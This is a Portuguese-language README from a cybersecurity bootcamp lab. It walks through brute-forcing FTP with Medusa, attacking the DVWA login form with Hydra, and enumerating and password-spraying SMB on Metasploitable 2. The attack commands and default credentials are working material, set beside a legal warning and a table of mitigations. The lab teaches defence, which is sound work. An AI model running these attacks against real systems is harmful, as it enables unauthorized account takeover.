# 🔐 Simulando Ataques de Força Bruta com Medusa e Kali Linux

> Projeto prático do bootcamp **Santander — Cibersegurança do Zero à Prática** (DIO).
> Laboratório de auditoria de senhas em ambiente controlado e isolado, usando **Kali Linux** como máquina atacante e **Metasploitable 2** como alvo vulnerável.

![Kali](https://img.shields.io/badge/Kali%20Linux-2025.4-557C94?logo=kalilinux&logoColor=white)
![Medusa](https://img.shields.io/badge/Ferramenta-Medusa-red)
![VirtualBox](https://img.shields.io/badge/Virtualiza%C3%A7%C3%A3o-VirtualBox-183A61?logo=virtualbox&logoColor=white)
![Status](https://img.shields.io/badge/Uso-Apenas%20Laborat%C3%B3rio-green)

---

## ⚠️ Aviso legal e ético

Todo o conteúdo deste repositório foi executado em um **laboratório próprio, isolado em rede host-only, sem acesso à internet**. O Metasploitable 2 é uma máquina virtual criada **de propósito** para treino de segurança.

**Executar ataques de força bruta contra sistemas de terceiros sem autorização por escrito é crime** no Brasil (Lei 12.737/2012 — "Lei Carolina Dieckmann" — e Código Penal, art. 154-A), além de violar a LGPD. Pentest real só com contrato e escopo definido.

---

## 📑 Sumário

1. [Objetivo](#-objetivo)
2. [Conceitos](#-conceitos-forca-bruta)
3. [Arquitetura do laboratório](#-arquitetura-do-laboratorio)
4. [Preparação do ambiente](#-preparacao-do-ambiente)
5. [Reconhecimento (Nmap)](#-etapa-1--reconhecimento-com-nmap)
6. [Wordlists](#-etapa-2--wordlists)
7. [Cenário 1 — Força bruta em FTP (Medusa)](#-cenario-1--forca-bruta-em-ftp-com-medusa)
8. [Cenário 2 — Formulário web / DVWA (Hydra)](#-cenario-2--forca-bruta-em-formulario-web-dvwa)
9. [Cenário 3 — Password spraying em SMB](#-cenario-3--password-spraying-em-smb-com-enumeracao)
10. [Validação de acesso](#-validacao-de-acesso)
11. [Medidas de mitigação](#-medidas-de-mitigacao-defesa)
12. [Limitações do Medusa](#-limitacoes-do-medusa)
13. [Estrutura do repositório](#-estrutura-do-repositorio)
14. [Referências](#-referencias)

---

## 🎯 Objetivo

Demonstrar, na prática e de forma documentada, como um atacante tenta obter credenciais por **tentativa e erro** em diferentes serviços (FTP, HTTP/formulário web e SMB) — e, a partir de cada ataque, derivar a **medida de defesa** correspondente. O foco é entender o risco para saber **mitigá-lo**.

---

## 🧠 Conceitos (força bruta)

**Força bruta** é testar automaticamente muitas combinações de usuário + senha até uma funcionar. Principais variações usadas aqui:

| Técnica | Como funciona | Onde apliquei |
|---|---|---|
| **Ataque de dicionário** | Testa uma lista de senhas prováveis (wordlist) | FTP e DVWA |
| **Password spraying** | 1 senha comum contra **vários** usuários (evita bloqueio de conta) | SMB |
| **Enumeração + ataque em cadeia** | Descobrir usuários e usar essa lista no ataque seguinte | SMB |

> Força bruta não "quebra" criptografia — ela explora **senhas fracas/previsíveis** e a **ausência de proteções** (sem limite de tentativas, sem MFA).

---

## 🗺️ Arquitetura do laboratório

```
┌──────────────────────┐        Rede host-only (isolada)        ┌───────────────────────────┐
│   Kali Linux          │        192.168.56.0/24                 │   Metasploitable 2         │
│   (atacante)          │ ─────────────────────────────────────▶│   (alvo vulnerável)        │
│   192.168.56.101      │     Medusa / Hydra / Nmap / smbclient  │   192.168.56.102           │
└──────────────────────┘                                        │   FTP 21 · SSH 22 · HTTP 80 │
                                                                 │   SMB 139/445 · MySQL 3306 │
                                                                 └───────────────────────────┘
```

- **Virtualizador:** Oracle VirtualBox
- **Rede:** *Host-only* (sem saída para a internet) — mantém o alvo vulnerável isolado
- **Credencial padrão do Metasploitable:** `msfadmin` / `msfadmin`

---

## 🛠️ Preparação do ambiente

1. Baixe o **Kali Linux** (imagem para VirtualBox) e o **Metasploitable 2**.
2. Importe/anexe as duas VMs no VirtualBox.
   > O Metasploitable 2 vem em formato VMware (`.vmdk`): crie uma VM Linux e **anexe o disco existente**, não há "instalação".
3. Em **ambas** as VMs: `Configurações → Rede → Adaptador → Rede só de hospedeiro (Host-only)`.
   > Dica: no Kali, deixe o Adaptador 1 em NAT (internet para instalar ferramentas) e o Adaptador 2 em Host-only (o laboratório).
4. Suba as duas VMs e confirme a conectividade a partir do Kali:

```bash
ping -c 3 192.168.56.102
```

---

## 🔎 Etapa 1 — Reconhecimento com Nmap

Antes de atacar, mapeie os serviços expostos pelo alvo:

```bash
# versão dos serviços nas portas de interesse
nmap -sV -p 21,22,80,139,445,3306 192.168.56.102

# (opcional) varredura completa
nmap -sV -p- 192.168.56.102
```

**Resultado esperado (resumo):**

| Porta | Serviço | Uso no desafio |
|---|---|---|
| 21 | vsftpd (FTP) | Cenário 1 |
| 22 | OpenSSH | (extra) |
| 80 | Apache + **DVWA** | Cenário 2 |
| 139/445 | Samba (SMB) | Cenário 3 |
| 3306 | MySQL | (extra) |

📸 *Print sugerido:* `images/02-nmap.png`

---

## 📝 Etapa 2 — Wordlists

Listas simples e direcionadas (ver pasta [`wordlists/`](wordlists/)):

- [`usuarios.txt`](wordlists/usuarios.txt) — usuários comuns + contas do Metasploitable
- [`senhas.txt`](wordlists/senhas.txt) — senhas fracas/campeãs de vazamentos

Criando/estendendo listas no Kali:

```bash
# manualmente
nano usuarios.txt

# gerar por padrão de caracteres (crunch): 4 a 6 chars
crunch 4 6 abcdefghijklmnopqrstuvwxyz0123456789 -o lista.txt

# wordlist gigante pronta do Kali (14 milhões de senhas vazadas)
gunzip /usr/share/wordlists/rockyou.txt.gz
```

---

## 💥 Cenário 1 — Força bruta em FTP com Medusa

```bash
medusa -h 192.168.56.102 -U wordlists/usuarios.txt -P wordlists/senhas.txt -M ftp -f
```

| Flag | Significado |
|---|---|
| `-h` | host alvo |
| `-U` | arquivo de **usuários** |
| `-P` | arquivo de **senhas** |
| `-M ftp` | módulo/serviço |
| `-f` | para no 1º acerto |

**Resultado esperado:** uma linha com `[SUCCESS]` revelando uma credencial válida (ex.: `msfadmin:msfadmin`).

📸 *Print sugerido:* `images/03-medusa-ftp.png`

---

## 🌐 Cenário 2 — Força bruta em formulário web (DVWA)

O DVWA já vem no Metasploitable 2 em `http://192.168.56.102/dvwa` (login padrão `admin` / `password`). Aqui automatizamos tentativas no **formulário de login** com o Hydra.

**1) Descubra a string de falha** — abra o login no navegador, erre de propósito e veja a mensagem (ou use **F12 → Network** para ver os campos enviados).

**2) Rode o Hydra** (`http-post-form`):

```bash
hydra -l admin -P wordlists/senhas.txt 192.168.56.102 http-post-form \
  "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed" -f
```

- `^USER^` / `^PASS^` → substituídos a cada tentativa
- última parte (`Login failed`) → texto que aparece **quando falha**; o Hydra assume sucesso quando ele **some**
- o DVWA do Metasploitable 2 (v1.0.7) **não usa token CSRF** no login, então a forma simples funciona

> Variante avançada: a própria página `vulnerabilities/brute/` do DVWA é um alvo clássico (exige cookie de sessão autenticado).

📸 *Print sugerido:* `images/06-dvwa-hydra.png`

---

## 📡 Cenário 3 — Password spraying em SMB (com enumeração)

Ataque **em cadeia**: primeiro enumero usuários, depois faço *spraying* (uma senha para todos).

**1) Enumeração de usuários/compartilhamentos:**

```bash
enum4linux -a 192.168.56.102          # enumeração completa
smbclient -L //192.168.56.102 -N      # lista shares (sessão nula)
```

**2) Password spraying com Medusa** (1 senha → N usuários, evita bloqueio de conta):

```bash
medusa -h 192.168.56.102 -U wordlists/usuarios.txt -p "msfadmin" -M smbnt
```

📸 *Prints sugeridos:* `images/04-smb-enum.png`, `images/05-smb-spraying.png`

---

## ✅ Validação de acesso

Encontrou credencial válida? **Prove** que funciona (prova de conceito):

```bash
# acessar um compartilhamento SMB
smbclient //192.168.56.102/tmp -U msfadmin
#   smb: \> ls
#   smb: \> get arquivo.txt

# ou logar via FTP
ftp 192.168.56.102
```

📸 *Print sugerido:* `images/07-validacao-smbclient.png`

---

## 🛡️ Medidas de mitigação (defesa)

Cada ataque acima aponta direto para uma correção. **Esta é a parte mais importante do desafio.**

| Vulnerabilidade explorada | Medida de mitigação |
|---|---|
| Senhas fracas / padrão | Política de senhas fortes + troca de credenciais padrão |
| Sem limite de tentativas | **Account lockout** (bloqueio após N erros) + *rate limiting* |
| Sem segundo fator | **MFA/2FA** em todos os serviços expostos |
| Login web sem proteção | CAPTCHA, token CSRF, atraso progressivo, WAF |
| SMB com sessão nula | Desativar sessão nula e enumeração anônima |
| Contas de serviço com excesso de poder | **Princípio do menor privilégio** |
| Ataques passam despercebidos | Monitoramento/alertas de login (SIEM), detecção de anomalias |
| Credential stuffing | Senha **única** por serviço + checagem contra bases de vazamento |

---

## 🚧 Limitações do Medusa

- Só faz ataques **online** (não quebra hashes — isso é John the Ripper / Hashcat).
- É **barulhento**: gera muitos logs e dispara IDS/alertas; não é furtivo.
- Perde eficácia contra **lockout, rate limiting, CAPTCHA e MFA**.
- Depende 100% da **qualidade da wordlist** — senha fora da lista = sem resultado.

---

## 📂 Estrutura do repositório

```
desafio-medusa-bruteforce/
├── README.md                     # este documento
├── wordlists/
│   ├── usuarios.txt              # lista de usuários
│   └── senhas.txt                # lista de senhas comuns
├── scripts/
│   └── ataque-forca-bruta.sh     # automação dos 3 cenários
└── images/                       # suas capturas de tela (evidências)
```

Rodando o script de automação no Kali:

```bash
cd scripts
chmod +x ataque-forca-bruta.sh
./ataque-forca-bruta.sh 192.168.56.102
```

---

## 📚 Referências

- [Kali Linux — Site Oficial](https://www.kali.org/)
- [Medusa — Documentação](http://foofus.net/goons/jmk/medusa/medusa.html)
- [Nmap — Manual Oficial](https://nmap.org/book/man.html)
- [DVWA — Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
- [Metasploitable 2 — Rapid7](https://docs.rapid7.com/metasploit/metasploitable-2/)
- [OWASP — Brute Force Attack](https://owasp.org/www-community/attacks/Brute_force_attack)

---

<p align="center"><sub>Projeto educacional — bootcamp Santander/DIO · uso restrito a laboratório autorizado e isolado.</sub></p>
